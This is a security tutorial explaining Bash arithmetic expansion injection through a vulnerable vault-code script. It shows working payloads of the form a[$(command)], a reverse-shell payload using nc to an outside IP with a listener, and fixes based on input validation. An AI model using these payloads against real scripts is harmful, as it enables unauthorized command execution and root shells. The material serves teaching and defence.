# Arithmetic expansion injection in Bash

## Is it vulnerable?

```bash
#!/usr/bin/env bash
# vault-check.sh

read -r -p "Vault code: " code

if [[ "${code}" -eq 1337 ]]; then
  echo "Vault open"
else
  echo "Access denied"
fi
```

The input is quoted. There is no `eval` or `sh -c`. The script only compares a number.

Do you think it is vulnerable?

Yes. This input runs a command:

```text
a[$(id >&2)]
```

The script still prints `Access denied`, but `id` already executed while the comparison was being evaluated.

## The attack technique

The payload is an array reference with a command substitution inside the subscript:

```text
a[$(command)]
```

The trick works because of how the arithmetic comparison processes its operand.

1. `[[ "${code}" -eq 1337 ]]` is an arithmetic test. Bash takes the left operand and evaluates it as an arithmetic expression.
2. `a[$(command)]` is valid arithmetic syntax. It means "read the array element of `a` at this index".
3. To find the index, bash must evaluate the text inside the brackets.
4. The subscript `$(command)` is command substitution. Bash runs the command and uses its output as the index.
5. The command has executed, even if the resulting index is not a valid number or the comparison ends up false.

In other words, `a[]` gives the command substitution a place to live inside an arithmetic expression. It does not bypass quoting or exploit a parser bug. It is simply valid arithmetic grammar that includes an expression slot.

A minimal demonstration:

```bash
$ a=()
$ echo $(( a[$(id -u)] ))
0
```

`id -u` runs and returns `1000`. Bash uses that as the subscript. Element `a[1000]` is empty, and an empty array element evaluates to `0`. The value is irrelevant; the command already ran.

The same happens through a variable:

```bash
$ payload='a[$(id >&2)]'
$ echo $(( payload ))
uid=1000(kali) gid=1000(kali) groups=1000(kali)
0
```

## Why plain command substitution does not work

A normal payload fails:

```text
Vault code: $(id)
```

Bash reports:

```text
arithmetic syntax error: operand expected (error token is "$(id)")
```

The same happens with classic command injection characters. A semicolon, pipe, or redirection is not valid arithmetic syntax, and a backtick expression is not an operand.

The reason is that the shell is not parsing a command line at this point. The value arrived through normal word expansion, then `-eq` passed it to the arithmetic expression parser.

That parser has its own grammar. It understands numbers, variable names, array references, operators such as `+`, `-`, `*`, `/`, `%`, `==`, and `<=`, assignments, commas, and arithmetic functions such as `cos(...)`.

It does not accept `$()` as a standalone operand. Command substitution is not part of the arithmetic grammar there, so parsing fails before anything runs.

The array form changes that. `a[$(id)]` is a valid arithmetic operand, and its subscript is itself an arithmetic expression where command substitution is allowed. That is the entire difference between `$(id)` and `a[$(id)]`.

## Effects happen before errors

With the vulnerable script:

```bash
code='a[$(id >&2)]'
[[ "${code}" -eq 1337 ]]
```

Bash prints the output of `id`, then may complain about a bad subscript or treat the index as an unset variable. The test evaluates false.

The error does not matter. Expansion and command substitution happen during evaluation. A failed comparison or syntax error afterward cannot undo the side effect.

## Other arithmetic contexts

The same primitive applies anywhere attacker-controlled text is evaluated as arithmetic:

```bash
echo $(( "$input" ))
(( value = input ))
let "result = input"

typeset -i number
number="$input"

array[$input]=1

echo "${var:offset:length}"
```

In each case, a value like `x[$(command)]` can trigger command execution during evaluation.

## Escalating to a root shell

If the script runs as root, or an attacker controls the argument to a privileged helper that builds a shell command, the injected command runs with those privileges.

Privilege check:

```text
a[$(id >&2)]
```

Reverse shell:

```text
a[$(nc 192.168.132.217 4445 -e /bin/sh)]
```

Listener:

```bash
nc -lvnp 4445
```

## Why this is easy to miss

The code looks like a numeric check, so it is natural to assume the worst input can do is cause a syntax error.

But bash arithmetic is a small expression language. It expands variables, evaluates array subscripts, and permits command substitution inside those subscripts. Quoting protects against word splitting and globbing, not arithmetic evaluation.

## How to fix it

Validate input as a strict integer before it reaches an arithmetic context:

```bash
case "${code}" in
  ''|*[!0-9]*)
    echo "Invalid code"
    exit 1
    ;;
esac

if (( code == 1337 )); then
  echo "Vault open"
fi
```

Other rules:

- Use string comparison for fixed values: `[[ "$code" == "1337" ]]`.
- Do not pass untrusted input to `eval`, `let`, `(( ))`, `$(( ))`, or numeric variables.
- Do not use untrusted input as an array subscript.
- Do not run privileged scripts on attacker-controlled arithmetic.
- Remember that quoting does not prevent arithmetic injection.

## References

- Bash manual, Arithmetic Expansion: https://www.gnu.org/software/bash/manual/bash.html#Arithmetic-Expansion
- Bash manual, Shell Arithmetic: https://www.gnu.org/software/bash/manual/bash.html#Shell-Arithmetic
- Bash manual, Arrays: https://www.gnu.org/software/bash/manual/bash.html#Arrays
- Arithmetic operation in shell script can be exploited: https://dev.to/greymd/eq-can-be-critically-vulnerable-338m
- NCC Group, Shell Arithmetic Expansion and Evaluation Abuse: https://www.nccgroup.com/research/shell-arithmetic-expansion-and-evaluation-abuse/
- Bash arithmetic expansion injection discussion: https://unix.stackexchange.com/questions/482577/bash-arithmetic-expansion-seems-to-be-prone-to-injection-attacks
- OWASP, Command Injection: https://owasp.org/www-community/attacks/Command_Injection
